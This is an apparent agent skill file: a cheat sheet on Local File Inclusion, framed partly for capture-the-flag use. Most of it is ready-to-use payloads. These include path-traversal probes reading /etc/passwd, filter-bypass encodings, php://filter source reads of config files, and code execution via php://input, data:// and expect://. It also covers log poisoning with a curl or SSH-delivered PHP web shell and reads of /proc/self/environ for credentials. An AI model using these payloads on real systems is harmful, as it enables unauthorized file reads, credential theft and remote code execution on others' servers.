---
name: lfi
description: Local File Inclusion detection and exploitation. Covers basic LFI, directory traversal, PHP wrappers, log poisoning, and file read techniques.
---

# Local File Inclusion (LFI)

## Detection

Test parameters that accept filenames or paths: `?file=`, `?page=`, `?path=`, `?template=`, `?include=`, `?doc=`, `?lang=`.

### Initial Probes

```
?page=../../../etc/passwd
?page=....//....//....//etc/passwd
?page=..%2f..%2f..%2fetc/passwd
?page=/etc/passwd
```

If the response contains passwd file contents, LFI is confirmed.

## Directory Traversal Sequences

Different systems and filters respond to different traversal patterns:

```
../../../etc/passwd           # Basic
..\\..\\..\\windows\\win.ini  # Windows backslash
....//....//....//etc/passwd  # Double dot bypass (filter strips ../ once)
..%2f..%2f..%2fetc/passwd     # URL-encoded slash
..%252f..%252fetc/passwd      # Double URL-encoded slash
..%c0%af..%c0%afetc/passwd    # Unicode/overlong UTF-8
..%5c..%5c..%5cetc/passwd     # URL-encoded backslash
/....\/....\/etc/passwd       # Mixed slashes
```

## PHP Wrappers

PHP wrappers are the most powerful LFI vector. These work when `include()`, `require()`, `include_once()`, or `require_once()` process user input.

### php://filter (Read Source Code)

```
# Base64 encode the target file to bypass PHP execution
?file=php://filter/convert.base64-encode/resource=index.php
?file=php://filter/convert.base64-encode/resource=/var/www/html/config.php

# Rot13 encoding (useful when base64 is filtered)
?file=php://filter/convert.iconv.utf-8.utf-7/resource=index.php
?file=php://filter/string.rot13/resource=index.php

# Chain filters
?file=php://filter/convert.iconv.utf-16le.utf-8/resource=index.php
```

Decode the base64 output to recover source code.

### php://input (Execute PHP Code)

```
POST /page?file=php://input HTTP/1.1
Content-Type: application/x-www-form-urlencoded

<?php system('id'); ?>
```

Requires `allow_url_include=On` in PHP config.

### data:// (Execute Inline Code)

```
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
# Decoded: <?php system('id'); ?>

?file=data://text/plain,<?php system('id'); ?>
```

Requires `allow_url_include=On`.

### expect:// (Execute Commands)

```
?file=expect://id
```

Requires the `expect` PHP extension.

### phar://

```
# If you can upload a ZIP/PNG with embedded PHP
?file=phar:///tmp/upload.zip/shell.php
?file=phar://./uploads/image.png/shell.php
```

## Log Poisoning

Inject PHP code into server logs, then include the log file.

### Apache Access Log

```
# Poison: send malicious User-Agent
curl -A "<?php system(\$_GET['c']); ?>" http://target/

# Include
?file=/var/log/apache2/access.log&c=id
?file=/var/log/apache/access.log&c=id
?file=/var/log/httpd/access_log&c=id
```

### Nginx Access Log

```
# Same poisoning technique
?file=/var/log/nginx/access.log&c=id
```

### SSH Auth Log

```
# Poison: connect with PHP code as username
ssh '<?php system($_GET["c"]); ?>'@target

# Include
?file=/var/log/auth.log&c=id
```

### Other Log Locations

```
/var/log/apache2/error.log
/var/log/mysql/mysql.log
/proc/self/fd/X         (enumerate X=0..20 for log file descriptors)
```

## /proc and Special Files

```
/proc/self/environ      # Environment variables (may contain flags, DB creds)
/proc/self/cmdline      # Current process command line
/proc/self/fd/X         # File descriptors (may expose log contents)
/proc/self/maps         # Memory mappings
/etc/environment        # System environment
/etc/hosts              # Hostname mappings
/proc/version           # Kernel version
```

## PHP Session File Inclusion

PHP stores session data in files. If you can control session content:

```
# Find session save path
?file=/tmp/sess_SESSIONID

# Session files contain serialized PHP data. If username or other
# user-controlled field is stored, inject PHP code there.
# Check cookies for PHPSESSID value.
?file=/var/lib/php/sessions/sess_SESSIONID
?file=/tmp/sess_SESSIONID
?file=C:/Windows/Temp/sess_SESSIONID
```

## Null Byte Truncation (PHP < 5.3.4)

```
?page=../../../etc/passwd%00
?page=../../../etc/passwd\x00
```

Older PHP versions truncate strings at null bytes, bypassing file extension appending.

## Path Truncation (PHP < 5.3)

```
# PHP truncates paths at 4096 characters
?page=../../../etc/passwd...................(repeat to 4096 chars)
```

## CTF Flag Locations

Check these paths in order:

```
/flag
/flag.txt
/home/*/flag.txt
/var/www/flag.php
/var/www/html/flag.php
/var/www/flag
/flag.php
/ctf/flag
/app/flag
/app/flag.txt
/tmp/flag
```

Always try to read source files with `php://filter` first. Flags are often hardcoded in PHP files or stored in configuration files (`config.php`, `.env`, `db.php`).
